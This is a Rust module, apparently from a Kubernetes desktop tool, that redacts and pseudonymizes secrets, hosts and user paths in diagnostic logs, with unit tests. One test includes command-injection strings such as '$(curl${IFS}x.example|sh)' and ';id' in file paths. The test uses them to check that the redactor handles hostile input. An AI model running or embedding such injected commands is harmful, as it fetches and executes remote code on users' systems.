                                )),
                            );
                        } else {
                            clean_cm.insert(
                                ck.clone(),
                                redact_json_inner(cv, is_secret_here, true, opts, pseudo, stats),
                            );
                        }
                    }
                    out.insert(k.clone(), Value::Object(clean_cm));
                    continue;
                }

                out.insert(
                    k.clone(),
                    redact_json_inner(v, is_secret_here, is_configmap_here, opts, pseudo, stats),
                );
            }
            Value::Object(out)
        }
        Value::Array(items) => Value::Array(
            items
                .iter()
                .map(|item| {
                    redact_json_inner(item, in_secret, in_configmap, opts, pseudo, stats)
                })
                .collect(),
        ),
        Value::String(s) => {
            let res = redact_text_with_stats(s, opts, pseudo);
            stats.merge(&res.stats);
            Value::String(res.sanitized)
        }
        other => other.clone(),
    }
}

pub fn redact_json_value_with_stats(
    value: &Value,
    opts: &RedactionOptions,
    pseudo: &mut Pseudonymizer,
) -> RedactionOutcome<Value> {
    let mut stats = RedactionStats::default();
    let sanitized = redact_json_inner(value, false, false, opts, pseudo, &mut stats);
    RedactionOutcome { sanitized, stats }
}

pub fn redact_json_value(value: &Value) -> Value {
    let mut pseudo = Pseudonymizer::new();
    redact_json_value_with_stats(value, &RedactionOptions::default(), &mut pseudo).sanitized
}

#[derive(Debug, Clone)]
pub struct AppPaths {
    pub data_dir: PathBuf,
    /// Where the data was before the product was renamed.
    pub legacy_data_dir: PathBuf,
    pub cache_dir: PathBuf,
    pub log_dir: PathBuf,
}

impl AppPaths {
    pub fn resolve() -> Self {
        if let Some(base) = BaseDirs::new() {
            let data_dir = base.config_dir().join("WackOps");
            let local = base.data_local_dir().join("WackOps");
            let cache_dir = local.join("cache");
            let log_dir = local.join("logs");
            Self {
                data_dir,
                legacy_data_dir: base.config_dir().join("Isakoso"),
                cache_dir,
                log_dir,
            }
        } else {
            let fallback = std::env::temp_dir().join("WackOps");
            Self {
                data_dir: fallback.join("data"),
                legacy_data_dir: std::env::temp_dir().join("Isakoso").join("data"),
                cache_dir: fallback.join("cache"),
                log_dir: fallback.join("logs"),
            }
        }
    }

    pub fn from_root(root: &Path) -> Self {
        Self {
            data_dir: root.join("roaming"),
            legacy_data_dir: root.join("legacy-roaming"),
            cache_dir: root.join("local").join("cache"),
            log_dir: root.join("local").join("logs"),
        }
    }

    pub fn ensure_dirs(&self) -> Result<(), DiagnosticsError> {
        fs::create_dir_all(&self.data_dir)?;
        fs::create_dir_all(&self.cache_dir)?;
        fs::create_dir_all(&self.log_dir)?;
        Ok(())
    }
}

pub struct DiagnosticsStore {
    paths: AppPaths,
    recent: Mutex<VecDeque<String>>,
}

impl DiagnosticsStore {
    pub fn new(paths: AppPaths) -> Self {
        let _ = paths.ensure_dirs();
        Self {
            paths,
            recent: Mutex::new(VecDeque::with_capacity(MAX_IN_MEMORY_LOGS)),
        }
    }

    pub fn paths(&self) -> &AppPaths {
        &self.paths
    }

    pub fn record(&self, level: &str, component: &str, message: &str) {
        let safe_msg = redact_text(message);
        let line = format!(
            "{} [{}] [{}] {}",
            Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Millis, true),
            level,
            component,
            safe_msg
        );

        if let Ok(mut guard) = self.recent.lock() {
            if guard.len() >= MAX_IN_MEMORY_LOGS {
                guard.pop_front();
            }
            guard.push_back(line.clone());

            let log_file = self.paths.log_dir.join("wackops.log");
            if let Ok(meta) = fs::metadata(&log_file)
                && meta.len() > MAX_LOG_FILE_BYTES
            {
                let rotated = self.paths.log_dir.join("wackops.log.1");
                let _ = fs::rename(&log_file, rotated);
            }

            if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(&log_file) {
                let _ = writeln!(f, "{line}");
            }
        }
    }

    pub fn recent_logs(&self) -> Vec<String> {
        self.recent
            .lock()
            .map(|g| g.iter().cloned().collect())
            .unwrap_or_default()
    }

    pub fn build_report(
        &self,
        app_version: &str,
        kubeconfig_sources: Vec<String>,
        active_contexts: usize,
    ) -> DiagnosticsReport {
        DiagnosticsReport {
            app_name: "WackOps".to_string(),
            app_version: app_version.to_string(),
            os_info: format!("{} {}", std::env::consts::OS, std::env::consts::ARCH),
            kubectl_dependency_required: false,
            kubeconfig_sources: kubeconfig_sources
                .into_iter()
                .map(|p| scrub_user_profile_paths(&redact_text(&p)))
                .collect(),
            active_contexts,
            log_dir: scrub_user_profile_paths(&self.paths.log_dir.display().to_string()),
            data_dir: scrub_user_profile_paths(&self.paths.data_dir.display().to_string()),
            recent_logs: self
                .recent_logs()
                .into_iter()
                .map(|l| scrub_user_profile_paths(&l))
                .collect(),
            ai_summary: None,
        }
    }

    pub fn export_zip(
        &self,
        target_path: &Path,
        report: &DiagnosticsReport,
    ) -> Result<PathBuf, DiagnosticsError> {
        if let Some(parent) = target_path.parent() {
            fs::create_dir_all(parent)?;
        }
        let file = File::create(target_path)?;
        let mut zip = ZipWriter::new(file);
        let options =
            SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);

        let report_json = serde_json::to_string_pretty(report)?;
        let safe_report = scrub_user_profile_paths(&redact_text(&report_json));
        zip.start_file("diagnostics-report.json", options)?;
        zip.write_all(safe_report.as_bytes())?;

        let logs_joined = self.recent_logs().join("\n");
        let safe_logs = scrub_user_profile_paths(&redact_text(&logs_joined));
        zip.start_file("logs/recent.log", options)?;
        zip.write_all(safe_logs.as_bytes())?;

        zip.finish()?;
        Ok(target_path.to_path_buf())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn leaves_out_ids_that_the_cluster_makes_but_not_those_of_an_app() {
        let id = "containerd://4be0e1afc2ad5b7d90c3f6a8127ed45b90aa63f1c2d4e5f60718293a4b5c6d7e";
        let uid = "7f3c1b52-98d4-4e1a-b0c7-2d5e8f9a6b31";
        let image = "ghcr.io/example/api@sha256:4be0e1afc2ad5b7d90c3f6a8127ed45b90aa63f1c2d4e5f60718293a4b5c6d7e";
        // A reference as a schema describes it, and IDs that an app has chosen
        let app = json!({
            "properties": { "apiVersion": {}, "kind": {}, "name": {}, "uid": { "type": "string" } },
            "datasource": { "name": "metrics", "type": "prometheus", "uid": uid },
            "containerID": "main", "machineID": "press-7"
        });
        let pod = json!({
            "kind": "Pod",
            "metadata": {
                "name": "api-0", "uid": uid, "creationTimestamp": "2026-12-30T19:00:02Z",
                "ownerReferences": [{ "apiVersion": "apps/v1", "kind": "ReplicaSet", "name": "api", "uid": uid }]
            },
            "spec": app.clone(),
            "status": { "nodeInfo": { "kubeletVersion": "v1.33.0", "machineID": "a", "systemUUID": "b", "bootID": "c" }, "containerStatuses": [{
                "name": "api", "containerID": id, "imageID": image,
                "lastState": { "terminated": { "exitCode": 137, "containerID": id } }
            }] }
        });
        let sanitized = |strip| {
            let opts = RedactionOptions {
                strip_k8s_metadata_bloat: strip,
                ..Default::default()
            };
            redact_json_value_with_stats(&pod, &opts, &mut Pseudonymizer::new())
        };
        let sent = sanitized(true);
        assert_eq!(sent.stats.stripped_k8s_fields, 7);
        assert_eq!(
            sent.sanitized,
            json!({
                "kind": "Pod",
                "metadata": {
                    "name": "api-0", "creationTimestamp": "2026-12-30T19:00:02Z",
                    "ownerReferences": [{ "apiVersion": "apps/v1", "kind": "ReplicaSet", "name": "api" }]
                },
                "spec": app,
                "status": { "nodeInfo": { "kubeletVersion": "v1.33.0" }, "containerStatuses": [{
                    "name": "api", "imageID": image,
                    "lastState": { "terminated": { "exitCode": 137 } }
                }] }
            })
        );
        assert_eq!(sanitized(false).sanitized["metadata"]["uid"], uid);
    }

    #[test]
    fn redacts_tokens_headers_keys_and_urls() {
        let input = "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c\n\
                     postgres://admin:supersecret@db.internal:5432/app\n\
                     redis://:redisOnlyPass123@cache.internal:6379/0\n\
                     https://storage.blob.core.windows.net/c/b?sig=abc123secret&X-Amz-Signature=deadbeef99\n\
                     Server=db;Password=MySemicolonPass!1;AccountKey=acctKey998877\n\
                     -----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----\n\
                     client-key-data: LS0tLS1CRUdJTiA=\n\
                     Cookie: session=topsecretcookie\n\
                     X-Vault-Token: hvs.CAESIJ4exampleVaultToken99999\n\
                     {\"token\": \"json-secret-tok\", \"password\": \"quoted pass with spaces\"}";
        let redacted = redact_text(input);
        assert!(!redacted.contains("eyJhbGciOiJIUzI1NiJ9"));
        assert!(!redacted.contains("supersecret"));
        assert!(!redacted.contains("redisOnlyPass123"));
        assert!(!redacted.contains("abc123secret"));
        assert!(!redacted.contains("deadbeef99"));
        assert!(!redacted.contains("MySemicolonPass!1"));
        assert!(!redacted.contains("acctKey998877"));
        assert!(!redacted.contains("MIIEowIBAAKCAQEA"));
        assert!(!redacted.contains("LS0tLS1CRUdJTiA"));
        assert!(!redacted.contains("topsecretcookie"));
        assert!(!redacted.contains("exampleVaultToken99999"));
        assert!(!redacted.contains("json-secret-tok"));
        assert!(!redacted.contains("quoted pass with spaces"));
        assert!(redacted.contains("[REDACTED_PRIVATE_KEY]"));
        assert!(redacted.contains("[REDACTED_PASS]"));
    }

    #[test]
    fn redacts_vendor_keys_jwts_yaml_blocks_and_high_entropy_preserving_uuids_and_sha256() {
        let input = "aws=AKIAIOSFODNN7EXAMPLE gh=ghp_1234567890abcdefghij1234567890123456 \
                     oai=sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz012345 \
                     jwt=eyJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJrdWJlIn0.signaturePayload12345 \
                     uuid=550e8400-e29b-41d4-a716-446655440000 \
                     image=ghcr.io/org/app@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef \
                     opaque=Kq8vN2xP9mZ4rT7wY1bC5fH3jL6nQ0sU8vX2zA4dE7g \n\
                     credentials:\n  password: |\n    super-multiline-secret-line-1\n    super-multiline-secret-line-2\n  normalKey: safe-value\n";
        let mut pseudo = Pseudonymizer::new();
        let res = redact_text_with_stats(input, &RedactionOptions::default(), &mut pseudo);
        assert!(!res.sanitized.contains("AKIAIOSFODNN7EXAMPLE"));
        assert!(!res.sanitized.contains("ghp_1234567890"));
        assert!(!res.sanitized.contains("sk-proj-AbCdEf"));
        assert!(!res.sanitized.contains("eyJhbGciOiJSUzI1NiJ9"));
        assert!(!res.sanitized.contains("super-multiline-secret-line-1"));
        assert!(!res.sanitized.contains("Kq8vN2xP9mZ4rT7wY1bC5fH3jL6nQ0sU8vX2zA4dE7g"));
        // Preserves allowlisted UUID, sha256 digest, and non-secret sibling YAML key
        assert!(res.sanitized.contains("550e8400-e29b-41d4-a716-446655440000"));
        assert!(
            res.sanitized
                .contains("sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef")
        );
        assert!(res.sanitized.contains("normalKey: safe-value"));
        assert!(res.stats.vendor_keys >= 3);
        assert!(res.stats.jwts >= 1);
        assert!(res.stats.high_entropy >= 1);
    }

    #[test]
    fn redacts_kubernetes_secret_nested_last_applied_env_args_and_configmap() {
        let payload = json!({
            "kind": "Secret",
            "metadata": {
                "name": "db-creds",
                "managedFields": [{"manager": "kubectl"}],
                "annotations": {
                    "kubectl.kubernetes.io/last-applied-configuration": "{\"data\":{\"password\":\"c2VjcmV0\"}}"
                }
            },
            "data": { "password": "c2VjcmV0MTIz", "apiKey": "a2V5NDU2" }
        });
        let safe = redact_json_value(&payload);
        assert_eq!(safe["data"]["password"], "[REDACTED]");
        assert_eq!(safe["data"]["apiKey"], "[REDACTED]");
        assert_eq!(
            safe["metadata"]["annotations"]["kubectl.kubernetes.io/last-applied-configuration"],
            "[REDACTED]"
        );

        let pod = json!({
            "kind": "Pod",
            "metadata": {
                "name": "api-0",
                "managedFields": [{"manager": "kube-controller"}],
                "annotations": {
                    "kubectl.kubernetes.io/last-applied-configuration": "{\"spec\":{}}"
                }
            },
            "spec": {
                "containers": [{
                    "name": "api",
                    "command": ["/bin/app", "--password", "cliPassSecret", "--dsn=postgres://u:p@h/db"],
                    "env": [
                        {"name": "DB_PASSWORD", "value": "envSecretPass"},
                        {"name": "LOG_LEVEL", "value": "info"}
                    ]
                }]
            }
        });
        let mut pseudo = Pseudonymizer::new();
        let opts = RedactionOptions {
            strip_k8s_metadata_bloat: true,
            ..Default::default()
        };
        let pod_out = redact_json_value_with_stats(&pod, &opts, &mut pseudo);
        assert!(pod_out.sanitized["metadata"].get("managedFields").is_none());
        assert!(
            pod_out.sanitized["metadata"]["annotations"]
                .get("kubectl.kubernetes.io/last-applied-configuration")
                .is_none()
        );
        assert_eq!(
            pod_out.sanitized["spec"]["containers"][0]["env"][0]["value"],
            "[REDACTED_ENV_VALUE]"
        );
        assert_eq!(
            pod_out.sanitized["spec"]["containers"][0]["env"][1]["value"],
            "info"
        );
        assert_eq!(
            pod_out.sanitized["spec"]["containers"][0]["command"][2],
            "[REDACTED_ARG]"
        );
        assert_eq!(
            pod_out.sanitized["spec"]["containers"][0]["command"][3],
            "--dsn=[REDACTED_ARG]"
        );

        let cm = json!({
            "kind": "ConfigMap",
            "metadata": {"name": "app-cfg"},
            "data": {
                "app.env": "APP_ENV=prod\nSTRIPE_SECRET_KEY=my-raw-key\n",
                "DB_TOKEN": "raw-token-val"
            },
            "binaryData": {
                "blob.bin": "AAAA1234"
            }
        });
        let cm_out = redact_json_value_with_stats(&cm, &opts, &mut pseudo);
        assert_eq!(cm_out.sanitized["data"]["DB_TOKEN"], "[REDACTED_ENV_VALUE]");
        assert!(
            !cm_out.sanitized["data"]["app.env"]
                .as_str()
                .unwrap()
                .contains("my-raw-key")
        );
        assert_eq!(
            cm_out.sanitized["binaryData"]["blob.bin"],
            "<BINARY_DATA_OMITTED: 8 bytes>"
        );
    }

    #[test]
    fn pseudonymizer_maps_internal_ips_hosts_emails_and_paths_deterministically() {
        let mut pseudo = Pseudonymizer::new();
        let opts = RedactionOptions {
            scrub_network_and_pii: true,
            ..Default::default()
        };
        let input = r"Pod 10.42.0.15 talked to db.prod.svc.cluster.local and 10.42.0.15; owner alice@example.com path C:\Users\alice\.kube\config";
        let out = redact_text_with_stats(input, &opts, &mut pseudo);
        assert!(!out.sanitized.contains("10.42.0.15"));
        assert!(!out.sanitized.contains("db.prod.svc.cluster.local"));
        assert!(!out.sanitized.contains("alice@example.com"));
        assert!(!out.sanitized.contains(r"Users\alice"));
        assert!(out.sanitized.contains("[IP_1]"));
        assert!(out.sanitized.contains("[HOST_1]"));
        assert!(out.sanitized.contains("[EMAIL_1]"));
        assert!(out.sanitized.contains(r"C:\Users\[USER_1]"));
        // Deterministic repeat of same IP
        assert_eq!(out.sanitized.matches("[IP_1]").count(), 2);

        for (path, masked) in [
            ("/home/alice/.kube", "/home/[USER_1]/.kube"),
            ("/Users/alice/go/src", "/Users/[USER_1]/go/src"),
            (
                r#"{"log":"open \"/Users/alice\"","path":"C:\\Users\\alice","n":1}"#,
                r#"{"log":"open \"/Users/[USER_1]\"","path":"C:\\Users\\[USER_1]","n":1}"#,
            ),
            (
                "'/home/node', /home/node:ro, /home/node. (/home/)",
                "'/home/[USER_2]', /home/[USER_2]:ro, /home/[USER_2]. (/home/)",
            ),
            (
                "/home/$(curl${IFS}x.example|sh)z/a /home/node;id/a",
                "/home/$(curl${IFS}x.example|sh)z/a /home/[USER_2];id/a",
            ),
            // An earlier answer goes through this again
            (
                "/home/[USER_1]/x /home/[USER]/x C:\\Users\\[USER_2]",
                "/home/[USER_1]/x /home/[USER]/x C:\\Users\\[USER_2]",
            ),
            // Where a name with spaces ends is unknown, and the app says so (STILL_VISIBLE)
            (r"C:\Users\John Smith", r"C:\Users\[USER_3] Smith"),
        ] {
            let out = redact_text_with_stats(path, &opts, &mut pseudo);
            assert_eq!(out.sanitized, masked);
        }

        // The app tells operators that these stay visible (STILL_VISIBLE in AiContextManifest.tsx)
        let visible =
            "pod api-0 in payments on worker-1, db.payments, api.example.com, 8.8.8.8, fd00::12";
        let out = redact_text_with_stats(visible, &opts, &mut pseudo);
        assert_eq!(out.sanitized, visible);

        // The next request of a conversation goes on with the same placeholders
        let mut next = Pseudonymizer::continuing(&pseudo.hidden_names());
        assert_eq!(next.hidden_names(), pseudo.hidden_names());
        let text = "10.9.9.9 10.42.0.15 new.svc alice@example.com bob@example.com /home/node/x";
        let out = redact_text_with_stats(text, &opts, &mut next);
        let expected = "[IP_2] [IP_1] [HOST_2] [EMAIL_1] [EMAIL_2] /home/[USER_2]/x";
        assert_eq!(out.sanitized, expected);

        // A draft must not write one into the cluster
        for text in ["/home/[USER_1]/x", "/home/[USER]/x", "[EMAIL_1]", "[IP_2]"] {
            assert!(has_placeholder(text), "{text}");
        }
        assert!(!has_placeholder("[USER]"));
        let label = serde_json::json!({ "team.acme.internal/owner": "db.acme.internal" });
        let out = redact_json_value_with_stats(&label, &opts, &mut pseudo).sanitized;
        assert_eq!(out["team.acme.internal/owner"], "[HOST_2]");
    }

    #[test]
    fn exports_redacted_diagnostics_zip_without_user_profile_paths() {
        let tmp = std::env::temp_dir().join(format!("wackops-diag-{}", uuid::Uuid::new_v4()));
        let paths = AppPaths::from_root(&tmp);
        let store = DiagnosticsStore::new(paths);
        store.record(
            "INFO",
            "kube",
            "Connected with Authorization: Bearer secret-tok-123 from C:\\Users\\femi\\.kube\\config",
        );
        let report = store.build_report(
            "0.1.0",
            vec![r"C:\Users\femi\.kube\config".into()],
            2,
        );
        assert!(!report.kubeconfig_sources[0].contains("femi"));
        let zip_path = tmp.join("bundle.zip");
        store.export_zip(&zip_path, &report).unwrap();
        assert!(zip_path.exists());
        let logs = store.recent_logs().join("\n");
        assert!(!logs.contains("secret-tok-123"));
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn names_of_resources_are_not_taken_for_secrets() {
        for name in [
            "Pod/chat-70b-predictor-5d9f7c-x2kqp",
            "ai-serving/chat-70b-predictor-5d9f7c-x2kqp",
            "LLMInferenceService/ai-serving/chat-70b-predictor-5d9f7c",
            "Deployment/shop/checkout-api-5d9f7c6b48",
            "persistentvolumeclaim/data-checkout-api-postgres-0",
            "checkout-api-5d9f7c6b48-x2kqp_shop",
        ] {
            assert_eq!(redact_text(&format!("[{name}]")), format!("[{name}]"));
        }
        for secret in [
            "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            "Kabcdefgh/Zyxwvutsrq7Lmnop-Qrstuv92kd",
            "KabcdefghZyxwvutsrqLmnopQrstuv/ab1",
            "hooks/9f8a7c6e5d4b3a2f1e0d9c8b7a6f5e4d-x",
            "Pod/9f8a7c6e5d4b3a2f1e0d9c8b7a6f5e4d3c",
            "abc-def/Zk3LmN9pQr8StUv2WxYz5AbCdEf7GhIj",
            "Zk3LmN9pQr8StUv2WxYz5AbCdEf7GhIj/my-app",
            "ZkqLmNwpQrxStUvyWxYzvAbCdEfuGhIjZkqLmNwpQ/my-app",
            "app/q7x2m9k4w1z8c5v3b6n0j-my-app-x2kqp",
            "my-app_Zk3LmN9pQr8StUv2WxYz5AbCdEf7GhIj",
            "Zk3LmN9pQr8StUv2WxYz5AbCdEf7GhIj_my-app",
            "my-app-x2kqp_q7x2m9k4w1z8c5v3b6n0jz",
            "https://x.io/v1/hooks/0b9f6a3e-7c41-4d28-9e5a-1f8b2c6d7e90",
            "http://n8n/webhook/my-app/q7x2m-9k4w1-z8c5v-3b6n0/call",
            "/webhook/q7x2m-9k4w1-z8c5v-3b6n0-j4h7g/call",
            "x.io/v1/hooks/0b9f6a3e-7c41-4d28-9e5a-1f8b2c6d7e90",
            "zkqLmNwpQrxStUvyWxYzvAbCdEfuGhIj/my-app",
            "https://ghcr.io,https://x.io/trigger/0b9f6a3e-7c41-4d28-9e5a-1f8b2c6d7e90/call",
        ] {
            let sent = redact_text(&format!("value {secret} end"));
            assert!(!sent.contains(secret), "{secret}");
        }
        // The URL ends before the name
        for text in [
            "see https://x.io for Pod/chat-70b-predictor-5d9f7c-x2kqp",
            r#"{"url":"https://x.io","pod":"Pod/chat-70b-predictor-5d9f7c-x2kqp"}"#,
        ] {
            assert_eq!(redact_text(text), text);
        }
        let long = format!("https://x.io/{}.", "\u{e9}".repeat(2000));
        let hook = "trigger/q7x2m-9k4w1-z8c5v-3b6n0-j4h7g/call";
        assert!(!redact_text(&format!("{long}{hook}")).contains(hook));
    }

    #[test]
    fn high_entropy_redaction_never_panics_on_multibyte_utf8_prefix() {
        let mut pseudo = Pseudonymizer::new();
        let opts = RedactionOptions::default();
        // Multi-byte Yoruba + CJK + emoji within 12 bytes before a 32+ char high-entropy token
        let input = "Ìṣàkóso 🔑 token=aB9xK2mN7pQ4rS8tU1vW5yZ0cD3eF6gH9jK2";
        let out = redact_text_with_stats(input, &opts, &mut pseudo);
        assert!(out.sanitized.contains("Ìṣàkóso"));
        assert!(!out.sanitized.contains("aB9xK2mN7pQ4rS8tU1vW5yZ0cD3eF6gH9jK2"));
    }
}
